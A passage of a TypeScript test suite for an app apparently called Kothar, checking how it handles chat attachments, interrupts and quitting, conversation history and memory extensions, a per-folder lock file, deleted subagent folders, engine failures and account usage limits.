    const dir = attachmentsDir(t, 'main')
    expect(t.calls[0]?.prompt).toBe(
      'what is this?\n\nAttached files:\n' +
        `- ${dir}/shot.png (image/png)\n- ${dir}/big.jpg (image/jpeg)\n` +
        `- ${dir}/report.pdf (application/pdf)\n- ${dir}/icon.svg (image/svg+xml)`,
    )
    expect(t.calls[0]?.images).toEqual([
      { mimeType: 'image/png', base64: PNG.toString('base64') },
      { mimeType: 'image/jpeg', base64: BIG_JPEG.toString('base64') },
    ])

    const blind = setup({ ...createFakeAdapter(textScript, 0), imageInput: false })
    blind.handle({ type: 'chat.send', chatId: 'main', text: '', attachments: [upload('a.png', 'image/png', PNG)] })
    await until(() => statusOf(blind.core, 'main') === 'idle')
    expect(blind.calls[0]?.prompt).toBe(`Attached files:\n- ${attachmentsDir(blind, 'main')}/a.png (image/png)`)
    expect(blind.calls[0]?.images).toEqual([])
  })

  it('replays earlier files as paths only, sending images only with their own turn', async () => {
    const t = setup(textScript)
    const chat = folderChat(t)
    const dir = attachmentsDir(t, chat.id)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'first', attachments: [upload('one.png', 'image/png', PNG)] })
    await until(() => statusOf(t.core, chat.id) === 'idle')
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'second', attachments: [upload('two.png', 'image/png', 'b')] })
    await until(() => statusOf(t.core, chat.id) === 'idle')
    const prompt = t.calls[1]?.prompt ?? ''
    expect(prompt).toContain(`kind="user">\nfirst\n\nAttached files:\n- ${dir}/one.png (image/png)\n</message>`)
    expect(prompt.endsWith(`second\n\nAttached files:\n- ${dir}/two.png (image/png)`)).toBe(true)
    expect(t.calls[1]?.images).toEqual([{ mimeType: 'image/png', base64: Buffer.from('b').toString('base64') }])
  })

  it("gives the engine the chat's own attachments folder once it exists, and never a parent's", async () => {
    const t = setup(textScript)
    t.handle({ type: 'chat.send', chatId: 'main', text: 'hi' })
    await until(() => statusOf(t.core, 'main') === 'idle')
    expect(t.calls[0]?.options.extraDirs).toBeUndefined()
    t.handle({ type: 'chat.send', chatId: 'main', text: 'see', attachments: [upload('a.txt', 'text/plain', 'a')] })
    await until(() => statusOf(t.core, 'main') === 'idle')
    t.handle({ type: 'chat.send', chatId: 'main', text: 'again' })
    await until(() => statusOf(t.core, 'main') === 'idle')
    expect(t.calls[1]?.options.extraDirs).toEqual([attachmentsDir(t, 'main')])
    expect(t.calls[2]?.options.extraDirs).toEqual([attachmentsDir(t, 'main')])

    const child = createChat(t, { name: 'Child' })
    t.handle({ type: 'chat.send', chatId: child.id, text: 'hi' })
    await until(() => statusOf(t.core, child.id) === 'idle')
    expect(t.calls[3]?.options.extraDirs).toBeUndefined()
    expect(t.calls[3]?.prompt).not.toContain('a.txt')
  })

  it('saves files sent during a turn at once, sends them with the queue, and deletes an unqueued one', async () => {
    const t = setup(permissionScript)
    const chat = folderChat(t)
    const dir = attachmentsDir(t, chat.id)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'one' })
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'two', attachments: [upload('two.png', 'image/png', PNG)] })
    t.handle({ type: 'chat.send', chatId: chat.id, text: '', attachments: [upload('three.txt', 'text/plain', '3')] })
    expect(readFileSync(join(dir, 'two.png'))).toEqual(PNG)
    const queue = chatOf(t.core, chat.id)?.queue ?? []
    expect(queue.map((q) => q.attachments?.map((a) => a.path))).toEqual([
      [join(dir, 'two.png')],
      [join(dir, 'three.txt')],
    ])
    t.handle({ type: 'chat.unqueue', chatId: chat.id, id: queue[1]!.id, confirms: true })
    t.handle({ type: 'chat.handedBack', chatId: chat.id, id: queue[1]!.id, saved: true })
    expect(existsSync(join(dir, 'three.txt'))).toBe(false)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'four', attachments: [upload('four.txt', 'text/plain', '4')] })

    await until(() => statusOf(t.core, chat.id) === 'waiting')
    const request = entriesOf(t.core, chat.id).find((e) => e.type === 'permission.requested')
    if (request?.type !== 'permission.requested') throw new Error('no request')
    t.handle({ type: 'permission.respond', chatId: chat.id, requestId: request.requestId, allow: true })
    await until(() => sentAttachments(t.core, chat.id).length === 3)

    const queued = entriesOf(t.core, chat.id).filter((e) => e.type === 'user.message').slice(1)
    expect(queued.map((e) => e.type === 'user.message' && e.text)).toEqual(['two', 'four'])
    expect(sentAttachments(t.core, chat.id).slice(1).map((list) => list.map((a) => a.path))).toEqual([
      [join(dir, 'two.png')],
      [join(dir, 'four.txt')],
    ])
    expect(t.calls[1]?.images).toEqual([{ mimeType: 'image/png', base64: PNG.toString('base64') }])
  })

  it('pins a sent file to the context by its saved path, even in a garage reached through a symlink', async () => {
    const garage = join(tempDir(), 'garage')
    symlinkSync(tempDir(), garage)
    const t = setup(textScript, garage)
    const chat = createChat(t, { name: 'App' })
    t.handle({ type: 'chat.send', chatId: chat.id, text: '', attachments: [upload('notes.md', 'text/markdown', 'N')] })
    await until(() => statusOf(t.core, chat.id) === 'idle')
    const path = sentAttachments(t.core, chat.id)[0]![0]!.path

    t.handle({ type: 'context.add', chatId: chat.id, section: 'files', path })
    expect(chatOf(t.core, chat.id)?.files).toEqual([path])
    t.handle({ type: 'context.remove', chatId: chat.id, section: 'files', path })
    expect(chatOf(t.core, chat.id)?.files).toEqual([])
  })

  it('keeps no files from a refused message, and deletes them with the chat', async () => {
    const t = setup(textScript)
    const chat = createChat(t, { name: 'Old' })
    const dir = attachmentsDir(t, chat.id)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'hi', attachments: [upload('a.txt', 'text/plain', 'a')] })
    await until(() => statusOf(t.core, chat.id) === 'idle')
    t.handle({ type: 'chat.create', name: 'Another' })
    t.handle({ type: 'chat.archive', chatId: chat.id, archived: true })
    const attachments = [upload('b.txt', 'text/plain', 'b')]
    expect(() => t.handle({ type: 'chat.send', chatId: chat.id, text: 'hi', attachments })).toThrow('archived')
    expect(existsSync(join(dir, 'b.txt'))).toBe(false)
    t.handle({ type: 'chat.delete', chatId: chat.id })
    expect(existsSync(dir)).toBe(false)
  })
})

describe('interrupt', () => {
  const ignoresInterrupt = (onInterrupt: (emit: (event: EngineEvent) => void) => void = () => {}) =>
    stubAdapter((_machine, _options, emit) => ({
      prompt() {
        emit({ type: 'turn.started' })
        emit({ type: 'text.delta', text: 'partial' })
      },
      interrupt: () => onInterrupt(emit),
      respond() {},
      close() {},
    }))

  it('shows the chat as stopping, then force-stops an engine that ignores the interrupt', async () => {
    let emitLate: ((event: EngineEvent) => void) | undefined
    const t = setup(ignoresInterrupt((emit) => (emitLate = emit)))
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'go' })
    t.handle({ type: 'chat.interrupt', chatId: chat.id })
    expect(statusOf(t.core, chat.id)).toBe('stopping')
    expect(t.messages).toContainEqual({ type: 'chat.status', chatId: chat.id, status: 'stopping' })
    await until(() => statusOf(t.core, chat.id) === 'idle')

    const entries = entriesOf(t.core, chat.id)
    expect(entries.slice(-2)).toMatchObject([
      { type: 'text.completed', text: 'partial' },
      { type: 'turn.completed', error: 'Interrupted' },
    ])
    expect(t.calls[0]).toMatchObject({ closed: true })
    emitLate?.({ type: 'turn.completed' })
    expect(entriesOf(t.core, chat.id)).toHaveLength(entries.length)
  })

  it('force-stops at once when asked, keeping the text streamed so far', () => {
    const t = setup(ignoresInterrupt())
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'go' })
    t.handle({ type: 'chat.interrupt', chatId: chat.id })
    t.handle({ type: 'chat.interrupt', chatId: chat.id, force: true })
    expect(statusOf(t.core, chat.id)).toBe('idle')
    expect(entriesOf(t.core, chat.id).slice(-2)).toMatchObject([
      { type: 'text.completed', text: 'partial' },
      { type: 'turn.completed', error: 'Interrupted' },
    ])
    expect(t.calls[0]).toMatchObject({ closed: true })
  })

  it('stays stopping while the engine winds down', () => {
    const t = setup(
      ignoresInterrupt((emit) =>
        emit({ type: 'permission.requested', requestId: 'r1', name: 'Bash', kind: 'shell', summary: 'ls', input: {} }),
      ),
    )
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'go' })
    t.handle({ type: 'chat.interrupt', chatId: chat.id })
    expect(statusOf(t.core, chat.id)).toBe('stopping')
  })

  it('closes a session gently once the engine stops in time', async () => {
    const t = setup(permissionScript)
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'go' })
    await until(() => statusOf(t.core, chat.id) === 'waiting')
    t.handle({ type: 'chat.interrupt', chatId: chat.id })
    await until(() => statusOf(t.core, chat.id) === 'idle')
    expect(t.calls[0]).toMatchObject({ closed: true })
    // real-time: absence check: outlasts the stop grace with no second turn end
    await new Promise((r) => setTimeout(r, TEST_STOP_GRACE_MS * 3))
    expect(entriesOf(t.core, chat.id).filter((e) => e.type === 'turn.completed')).toHaveLength(1)
  })

})

describe('history', () => {
  const longReply = (id: number) => `reply ${id} `.padEnd(3_000, '.')
  function writeLog(garage: string, chatId: string, count: number) {
    const dir = join(garage, 'chats', chatId)
    mkdirSync(dir, { recursive: true })
    const entries: ChatEntry[] = Array.from({ length: count }, (_, i) =>
      i % 2 ? { at, type: 'text.completed', text: longReply(i) } : { at, type: 'user.message', text: `question ${i}` },
    )
    writeFileSync(join(dir, 'log.jsonl'), entries.map((e) => JSON.stringify(e) + '\n').join(''))
  }

  it('without a memory extension, sends the latest messages that fit, oldest dropped first, and says so', async () => {
    const garage = tempDir()
    writeLog(garage, 'main', 80)
    writeFileSync(join(garage, 'chats', 'main', 'summaries.jsonl'), '{"id":0,"n":1,"text":"old","at":"x"}\n')
    const t = setup(textScript, garage)
    t.handle({ type: 'chat.send', chatId: 'main', text: 'next' })
    const prompt = t.calls[0]?.prompt ?? ''
    const shown = [...prompt.matchAll(/<message id="(\d+)"/g)].map(([, id]) => Number(id))
    expect(shown.at(-1)).toBe(79)
    expect(shown).toEqual(Array.from({ length: shown.length }, (_, i) => 80 - shown.length + i))
    expect(prompt).toContain(`(${80 - shown.length} of the 80 messages so far are left out: only the latest that fit are shown.)`)
    expect(prompt.length).toBeLessThan(WINDOW_MAX_CHARS + 500)
    expect(prompt).not.toMatch(/^\d+\+\d+\|/m)
    expect(prompt.endsWith('New message from the user:\n\nnext')).toBe(true)
    expect(t.calls[0]?.options.instructions).toBe([MAIN.instructions, rulesOf(t, 'scratch'), FILE_RULES, PROCESS_RULES, BROWSER_LAUNCH_RULES].join('\n\n'))
    expect(readFileSync(join(garage, 'chats', 'main', 'summaries.jsonl'), 'utf8')).toBe(
      '{"id":0,"n":1,"text":"old","at":"x"}\n',
    )
  })

  it('asks the first memory extension that is on for the view and its instructions, and the window when it is off', async () => {
    const seen: { chat: string; count: number; tools: boolean }[] = []
    const memory: Extension = {
      id: 'mem',
      name: 'Mem',
      description: '',
      enabledByDefault: true,
      memory: {
        view({ chat, messages, tools }) {
          seen.push({ chat: chat.id, count: messages.length, tools })
          return `VIEW OF ${messages.length}`
        },
        instructions: ({ tools }) => `READ THE VIEW (${tools})`,
      },
    }
    const second: Extension = { ...memory, id: 'mem2', memory: { view: () => 'SECOND' } }
    const t = setup(textScript, tempDir(), TEST_STOP_GRACE_MS, [mainExtension, memory, second])
    t.handle({ type: 'chat.send', chatId: 'main', text: 'one' })
    await until(() => statusOf(t.core, 'main') === 'idle')
    expect(t.calls[0]?.prompt).toBe('one')
    t.handle({ type: 'chat.send', chatId: 'main', text: 'two' })
    await until(() => statusOf(t.core, 'main') === 'idle')
    expect(t.calls[1]?.prompt).toBe('This is the conversation so far:\n\nVIEW OF 2\n\nNew message from the user:\n\ntwo')
    expect(t.calls[1]?.options.instructions).toBe(
      [MAIN.instructions, rulesOf(t, 'scratch'), FILE_RULES, PROCESS_RULES, BROWSER_LAUNCH_RULES, 'READ THE VIEW (false)'].join('\n\n'),
    )
    expect(seen.at(-1)).toEqual({ chat: 'main', count: 2, tools: false })

    t.handle({ type: 'extension.setEnabled', extensionId: 'mem', enabled: false })
    t.handle({ type: 'chat.send', chatId: 'main', text: 'three' })
    expect(t.calls[2]?.prompt).toContain('SECOND')
    t.handle({ type: 'extension.setEnabled', extensionId: 'mem2', enabled: false })
    await until(() => statusOf(t.core, 'main') === 'idle')
    t.handle({ type: 'chat.send', chatId: 'main', text: 'four' })
    expect(t.calls[3]?.prompt).toContain('<message id="0" kind="user">\none\n</message>')
    expect(t.calls[3]?.options.instructions).not.toContain('READ THE VIEW')
  })

  it("falls back to the window when a memory extension's view throws, and shows the error", async () => {
    const broken: Extension = {
      id: 'broken',
      name: 'Broken',
      description: '',
      enabledByDefault: true,
      memory: {
        view() {
          throw new Error('no view today')
        },
      },
    }
    const t = setup(textScript, tempDir(), TEST_STOP_GRACE_MS, [mainExtension, broken])
    t.handle({ type: 'chat.send', chatId: 'main', text: 'one' })
    await until(() => statusOf(t.core, 'main') === 'idle')
    t.handle({ type: 'chat.send', chatId: 'main', text: 'two' })
    expect(t.calls[1]?.prompt).toContain('<message id="0" kind="user">\none\n</message>')
    expect(t.messages).toContainEqual({ type: 'error', message: 'Broken: no view today' })
  })

  it('starts extensions once model calls can run, stops them when turned off or on quit, and starts them again', async () => {
    const events: string[] = []
    const worker: Extension = {
      id: 'worker',
      name: 'Subagent',
      description: '',
      enabledByDefault: true,
      onStart: () => void events.push('start'),
      onStop: () => void events.push('stop'),
    }
    const t = setup(textScript, tempDir(), TEST_STOP_GRACE_MS, [mainExtension, worker])
    expect(events).toEqual([])
    await t.core.refreshEngines()
    await t.core.refreshEngines()
    expect(events).toEqual(['start'])
    t.handle({ type: 'extension.setEnabled', extensionId: 'worker', enabled: false })
    t.handle({ type: 'extension.setEnabled', extensionId: 'worker', enabled: true })
    expect(events).toEqual(['start', 'stop', 'start'])
    await t.core.close()
    expect(events).toEqual(['start', 'stop', 'start', 'stop'])
  })

  it("gives extensions a chat's messages, files of their own in its folder, one-shot calls and errors", async () => {
    let host: ExtensionHost | undefined
    const extension: Extension = {
      id: 'reader',
      name: 'Reader',
      description: '',
      enabledByDefault: true,
      onStart: ({ host: given }) => void (host = given),
    }
    const plain = createFakeAdapter(textScript, 0)
    const models = [...FAKE_MODELS, SUMMARY_MODELS[0]!]
    const completions: CompleteOptions[] = []
    const fake: Adapter = {
      ...plain,
      detect: async (machine) => ({ ...(await plain.detect(machine)), models }),
      complete: async (_machine, request) => (completions.push(request), 'DONE'),
    }
    const t = setup(fake, tempDir(), TEST_STOP_GRACE_MS, [mainExtension, extension])
    await t.core.refreshEngines()
    t.handle({ type: 'chat.send', chatId: 'main', text: 'hello' })
    await until(() => statusOf(t.core, 'main') === 'idle')
    expect(host!.messages('main').map(({ id, kind, text }) => ({ id, kind, text }))).toEqual([
      { id: 0, kind: 'user', text: 'hello' },
      { id: 1, kind: 'talk', text: 'Hello' },
    ])

    const files = host!.chatStorage('main')
    expect(files.dir).toBe(join(t.garage, 'chats', 'main'))
    files.append('notes/a.txt', 'one\n')
    files.append('notes/a.txt', 'two\n')
    expect(files.read('notes/a.txt')).toBe('one\ntwo\n')
    for (const name of ['log.jsonl', 'LOG.JSONL', 'chat.json', 'attachments/x', '../other', '.']) {
      expect(() => files.write(name, 'x')).toThrow(/outside Reader's files in this chat/)
    }
    expect(() => host!.chatStorage('nope')).toThrow()

    expect(await host!.complete({ system: 'S', prompt: 'P', timeoutMs: 1000 })).toBe('DONE')
    expect(completions[0]).toMatchObject({ system: 'S', prompt: 'P', model: SUMMARY_MODELS[0], cwd: join(t.garage, 'work', 'scratch') })
    host!.error('it broke')
    expect(t.messages).toContainEqual({ type: 'error', message: 'Reader: it broke' })
  })
})

describe('quit', () => {
  const ignoresInterrupt = () =>
    stubAdapter((_machine, _options, emit) => ({
      prompt() {
        emit({ type: 'turn.started' })
        emit({ type: 'text.delta', text: 'partial' })
      },
      interrupt() {},
      respond() {},
      close() {},
    }))

  it('asks a busy engine to stop first and closes its session once the turn ends', async () => {
    const t = setup(permissionScript)
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'go' })
    await until(() => statusOf(t.core, chat.id) === 'waiting')
    await t.core.close()
    expect(t.calls[0]).toMatchObject({ interrupted: true, closed: true })
    expect(entriesOf(t.core, chat.id).at(-1)).toMatchObject({ type: 'turn.completed', error: 'Interrupted' })
  })

  it('shows a busy chat as stopping and forces it after the stop grace', async () => {
    const t = setup(ignoresInterrupt())
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'go' })
    let closed = false
    const closing = t.core.close().then(() => (closed = true))
    expect(t.calls[0]).toMatchObject({ interrupted: true, closed: false })
    expect(statusOf(t.core, chat.id)).toBe('stopping')
    expect(closed).toBe(false)
    await closing
    expect(t.calls[0]?.closed).toBe(true)
    expect(entriesOf(t.core, chat.id).slice(-2)).toMatchObject([
      { type: 'text.completed', text: 'partial' },
      { type: 'turn.completed', error: 'Interrupted' },
    ])
  })

  it('ends a running turn as Interrupted, without saying the user stopped it; their Stop does', async () => {
    const waits = () => stubAdapter((_machine, _options, emit) => ({
      prompt: () => emit({ type: 'turn.started' }),
      interrupt: () => emit({ type: 'turn.completed', error: 'Interrupted', errorKind: 'interrupted' }),
      respond() {},
      close() {},
    }))
    const end = (t: ReturnType<typeof setup>, id: string) => entriesOf(t.core, id).at(-1)
    const t = setup(waits())
    const stopped = folderChat(t)
    t.handle({ type: 'chat.send', chatId: stopped.id, text: 'go' })
    t.handle({ type: 'chat.interrupt', chatId: stopped.id })
    expect(end(t, stopped.id)).toMatchObject({ error: 'Interrupted', byUser: true })
    // The next turn's end is its own.
    t.handle({ type: 'chat.send', chatId: stopped.id, text: 'go' })
    await t.core.close()
    expect(end(t, stopped.id)).toMatchObject({ error: 'Interrupted' })
    expect(end(t, stopped.id)).not.toHaveProperty('byUser')
  })

  it('skips the interrupt on a forced quit and closes every session at once', async () => {
    const t = setup(ignoresInterrupt())
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'go' })
    await t.core.close(true)
    expect(t.calls[0]).toMatchObject({ closed: true })
    expect(t.calls[0]?.interrupted).toBeUndefined()
    expect(statusOf(t.core, chat.id)).toBe('idle')
  })

  it('ends a waiting quit when it is forced', async () => {
    const longGraceMs = 60_000
    const t = setup(ignoresInterrupt(), tempDir(), longGraceMs)
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'go' })
    const start = performance.now()
    const closing = t.core.close()
    await t.core.close(true)
    await closing
    expect(performance.now() - start).toBeLessThan(longGraceMs / 2)
    expect(t.calls[0]).toMatchObject({ interrupted: true, closed: true })
  })

  it('refuses new messages while quitting', () => {
    const t = setup(ignoresInterrupt())
    const busy = folderChat(t)
    const idle = folderChat(t)
    t.handle({ type: 'chat.send', chatId: busy.id, text: 'go' })
    void t.core.close()
    expect(() => t.handle({ type: 'chat.send', chatId: idle.id, text: 'hi' })).toThrow(/quitting/)
  })
})

describe('one core per garage', () => {
  it('a second Kothar on a garage in use fails at once and changes nothing there', async () => {
    const emits: ((event: EngineEvent) => void)[] = []
    const adapter = stubAdapter((_machine, _options, emit) => {
      emits.push(emit)
      return { prompt() {}, interrupt() {}, respond() {}, close() {} }
    })
    const garage = tempDir()
    // The first Kothar is another process: a lock with its live pid, and a worker mid-turn in a space mid-turn.
    const other = spawn('sleep', ['30'], { stdio: 'ignore' })
    try {
      const t = open(garage, [adapter], adapter.id)
      const space = createChat(t, { name: 'Space' })
      t.handle({ type: 'chat.send', chatId: space.id, text: 'go' })
      await until(() => emits.length === 1)
      const base = { engine: adapter.id, archived: false, createdAt: at, folders: [], files: [] }
      const worker = { id: 'w1', name: 'Subagent', parentId: space.id, worker: true, ...base }
      mkdirSync(join(garage, 'chats', worker.id))
      writeFileSync(join(garage, 'chats', worker.id, 'chat.json'), JSON.stringify(worker))
      writeFileSync(join(garage, 'chats', worker.id, 'log.jsonl'), JSON.stringify({ at, type: 'turn.started' }) + '\n')
      await t.core.close(true)
      cores = cores.filter((core) => core !== t.core)
      writeFileSync(join(garage, LOCK_FILE), JSON.stringify({ pid: other.pid, token: 'theirs' }) + '\n')
      const before = snapshot(garage)

      expect(() => open(garage, [adapter], adapter.id)).toThrow(
        `Kothar is already running on this main folder: ${garage}. It's process ${other.pid}.`,
      )
      expect(() => open(garage, [adapter], adapter.id)).toThrow(expect.objectContaining({ code: ALREADY_RUNNING }))
      expect(snapshot(garage)).toEqual(before)
      expect(existsSync(join(garage, 'chats', worker.id, 'log.jsonl'))).toBe(true)
    } finally {
      other.kill()
    }
  })

  it('takes over a lock whose process is gone, and gives it up on close', async () => {
    const garage = tempDir()
    const gone = spawn('true', [], { stdio: 'ignore' })
    await new Promise((resolve) => gone.once('exit', resolve))
    writeFileSync(join(garage, LOCK_FILE), JSON.stringify({ pid: gone.pid, token: 'stale' }) + '\n')
    const t = setup(textScript, garage)
    expect(JSON.parse(readFileSync(join(garage, LOCK_FILE), 'utf8')).pid).toBe(process.pid)
    await t.core.close(true)
    expect(existsSync(join(garage, LOCK_FILE))).toBe(false)
  })

  it('a chat whose folder is deleted mid-turn stops, with an error, and the core runs on', async () => {
    const emits: ((event: EngineEvent) => void)[] = []
    const closed: number[] = []
    const adapter = stubAdapter((_machine, _options, emit) => {
      emits.push(emit)
      return { prompt() {}, interrupt() {}, respond() {}, close: () => closed.push(emits.length) }
    })
    const t = setup(adapter)
    const chat = createChat(t, { name: 'Gone' })
    const other = createChat(t, { name: 'Other' })
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'go' })
    await until(() => emits.length === 1)
    rmSync(join(t.garage, 'chats', chat.id), { recursive: true, force: true })

    const tool = { toolId: 't1', name: 'Bash', kind: 'shell', summary: 'ls' } as const
    expect(() => emits[0]!({ type: 'tool.started', ...tool, input: {} })).not.toThrow()
    expect(t.messages).toContainEqual({ type: 'error', message: expect.stringContaining('is gone') })
    expect(statusOf(t.core, chat.id)).toBe('idle')
    expect(closed).toEqual([1])
    expect(() => emits[0]!({ type: 'turn.completed' })).not.toThrow()

    t.handle({ type: 'chat.send', chatId: other.id, text: 'still here' })
    await until(() => emits.length === 2)
    expect(statusOf(t.core, other.id)).toBe('running')
  })

  // A space with a worker saved on disk, on an engine whose sessions only end when the test says so.
  const withWorker = () => {
    const emits: ((event: EngineEvent) => void)[] = []
    const prompts: string[] = []
    const adapter = stubAdapter((_machine, _options, emit) => {
      emits.push(emit)
      return { prompt: (text) => prompts.push(String(text)), interrupt() {}, respond() {}, close() {} }
    })
    const first = setup(adapter)
    const space = createChat(first, { name: 'Space' })
    first.core.close()
    mkdirSync(join(first.garage, 'chats', 'sub'), { recursive: true })
    const saved = { id: 'sub', name: 'Sub', parentId: space.id, worker: true, engine: 'stub', createdAt: at }
    writeFileSync(join(first.garage, 'chats', 'sub', 'chat.json'), JSON.stringify(saved))
    const t = setup(adapter, first.garage)
    return { t, space, emits, prompts }
  }

  it('takes a subagent whose folder is deleted mid-turn off the list at once, and tells its lead why', async () => {
    const { t, space, emits, prompts } = withWorker()
    t.handle({ type: 'chat.send', chatId: 'sub', text: 'go' })
    await until(() => emits.length === 1)
    rmSync(join(t.garage, 'chats', 'sub'), { recursive: true, force: true })

    expect(() => emits[0]!({ type: 'text.delta', text: 'hi' })).not.toThrow()
    expect(() => emits[0]!({ type: 'turn.completed' })).not.toThrow()
    expect(t.messages).toContainEqual({ type: 'error', message: expect.stringContaining('is gone') })
    expect(t.messages).toContainEqual({ type: 'chat.removed', chatId: 'sub' })
    expect(chatOf(t.core, 'sub')).toBeUndefined()
    // The lead wakes with the worker's report, which says what happened.
    await until(() => emits.length === 2)
    expect(prompts.at(-1)).toContain('is gone')
    expect(statusOf(t.core, space.id)).toBe('running')
  })

  it('never leaves a stopped subagent stopping when its folder is gone and its session never ends', async () => {
    const { t, emits } = withWorker()
    t.handle({ type: 'chat.send', chatId: 'sub', text: 'go' })
    await until(() => emits.length === 1)
    rmSync(join(t.garage, 'chats', 'sub'), { recursive: true, force: true })
    t.handle({ type: 'chat.interrupt', chatId: 'sub' })
    expect(statusOf(t.core, 'sub')).toBe('stopping')
    // Stop's grace runs out; the forced stop can't write to the log, and the worker leaves anyway.
    await until(() => chatOf(t.core, 'sub') === undefined)
    expect(t.messages).toContainEqual({ type: 'chat.removed', chatId: 'sub' })
  })

  it('keeps a stopped space whose folder is gone listed, idle, so it can be deleted', async () => {
    const emits: ((event: EngineEvent) => void)[] = []
    const adapter = stubAdapter((_machine, _options, emit) => {
      emits.push(emit)
      return { prompt() {}, interrupt() {}, respond() {}, close() {} }
    })
    const t = setup(adapter)
    const chat = createChat(t, { name: 'Gone' })
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'go' })
    await until(() => emits.length === 1)
    rmSync(join(t.garage, 'chats', chat.id), { recursive: true, force: true })
    t.handle({ type: 'chat.interrupt', chatId: chat.id })
    await until(() => statusOf(t.core, chat.id) === 'idle')
    expect(t.messages).toContainEqual({ type: 'error', message: expect.stringContaining('is gone') })
    expect(t.messages).not.toContainEqual({ type: 'chat.removed', chatId: chat.id })
    t.handle({ type: 'chat.create', name: 'Another' })
    t.handle({ type: 'chat.delete', chatId: chat.id })
    expect(chatOf(t.core, chat.id)).toBeUndefined()
  })
})

describe('engine failures', () => {
  it('records an engine that throws on start and stays usable', () => {
    const t = setup(
      stubAdapter(() => {
        throw new Error('claude: command not found')
      }),
    )
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'hi' })
    expect(statusOf(t.core, chat.id)).toBe('idle')
    const last = entriesOf(t.core, chat.id).at(-1)
    expect(last).toMatchObject({ type: 'turn.completed', error: expect.stringContaining('command not found') })
    expect(t.messages).toContainEqual({ type: 'chat.entry', chatId: chat.id, entry: last })
    expect(t.messages.flatMap((m) => (m.type === 'chat.status' ? [m.status] : []))).toEqual(['running', 'idle'])
    expect(() => t.handle({ type: 'chat.send', chatId: chat.id, text: 'again' })).not.toThrow()
  })

  it('records an engine process that fails to spawn', async () => {
    const t = setup(
      stubAdapter((machine, options, emit) => {
        const proc = machine.spawn('kothar-test-missing-engine', [], { cwd: options.cwd })
        proc.onExit((code, stderr) => emit({ type: 'session.ended', error: stderr || `exited with code ${code}` }))
        return {
          prompt(text) {
            proc.write(text)
            emit({ type: 'turn.started' })
          },
          interrupt() {},
          respond() {},
          close: () => proc.kill(),
        }
      }),
    )
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'hi' })
    await until(() => statusOf(t.core, chat.id) === 'idle')
    const last = entriesOf(t.core, chat.id).at(-1)
    expect(last).toMatchObject({ type: 'session.ended', error: expect.stringContaining("Kothar couldn't find kothar-test-missing-engine.") })
  })

  it('does not prompt an engine that ended while starting', () => {
    let prompted = false
    const t = setup(
      stubAdapter((_machine, _options, emit) => {
        emit({ type: 'session.ended', error: 'no engine' })
        return {
          prompt() {
            prompted = true
            emit({ type: 'turn.started' })
          },
          interrupt() {},
          respond() {},
          close() {},
        }
      }),
    )
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'hi' })
    expect(statusOf(t.core, chat.id)).toBe('idle')
    expect(types(entriesOf(t.core, chat.id))).toEqual(['user.message', 'session.ended'])
    expect(prompted).toBe(false)
    expect(t.calls[0]?.closed).toBe(true)
  })
})

describe('accounts', () => {
  function setupAccounts(script: FakeStep[] = textScript, garage = tempDir()) {
    const logouts: string[] = []
    const fake = createFakeAdapter(script, 0)
    const logout = async (_machine: unknown, dir: string) => void logouts.push(dir)
    const adapter: Adapter = { ...fake, accounts: { ...fake.accounts!, logout } }
    const { adapter: wrapped, calls } = recording(adapter)
    return { ...open(garage, [wrapped, { ...stubAdapter(() => ({}) as never), id: 'plain' }], 'fake'), calls, logouts }
  }

  const accountsOf = (core: Core) => core.accounts().find((a) => a.engine === 'fake')!
  const accountDir = (garage: string, id: string) => join(garage, 'accounts', 'fake', id)

  async function signIn(t: ReturnType<typeof setupAccounts>) {
    t.handle({ type: 'account.login', engine: 'fake' })
    await until(() => accountsOf(t.core).login?.url !== undefined)
    t.handle({ type: 'account.code', engine: 'fake', code: 'ok' })
    await until(() => !accountsOf(t.core).login)
  }

  describe('usage limits', () => {
    const short = { kind: 'short' as const, status: 'warning' as const, resetsAt: '2030-01-01T05:00:00.000Z' }
    const weekly = { kind: 'weekly' as const, usedFraction: 0.4, resetsAt: '2030-01-05T00:00:00.000Z' }
    // As kept: each window with when it was reported.
    const dated = (...windows: object[]) => windows.map((w) => ({ ...w, at: expect.any(String) }))
    const limitsScript: FakeStep[] = [
      { type: 'turn.started' },
      { type: 'usage.updated', windows: [weekly] },
      { type: 'usage.updated', windows: [{ kind: 'short', status: 'ok' }] },
      { type: 'usage.updated', windows: [short] },
      { type: 'text.completed', text: 'Done.' },
      { type: 'turn.completed' },
    ]

    it('keeps the latest window of each kind in the account folder, out of the log, and sends it on live', async () => {
      const t = setupAccounts(limitsScript)
      const chat = createChat(t)
      t.handle({ type: 'chat.send', chatId: chat.id, text: 'Go' })
      await until(() => settled(t.core, chat.id) && entriesOf(t.core, chat.id).some((e) => e.type === 'turn.completed'))
      expect(types(entriesOf(t.core, chat.id))).not.toContain('usage.updated')
      // On disk a moment after it's reported (writeFileLater), the last report's a moment after the first's.
      const file = join(accountDir(t.garage, 'default'), 'usage.json')
      const read = () => JSON.parse(readFileSync(file, 'utf8'))
      await until(() => existsSync(file) && read().windows.some((w: { status?: string }) => w.status === 'warning'))
      const saved = read()
      expect(saved).toEqual({ windows: dated(weekly, short), at: expect.any(String) })
      const sent = t.messages.filter((m) => m.type === 'accounts.updated').at(-1) as any
      expect(sent.accounts.accounts[0].limits).toEqual(saved)
      expect(accountsOf(t.core).accounts[0]!.limits).toEqual(saved)
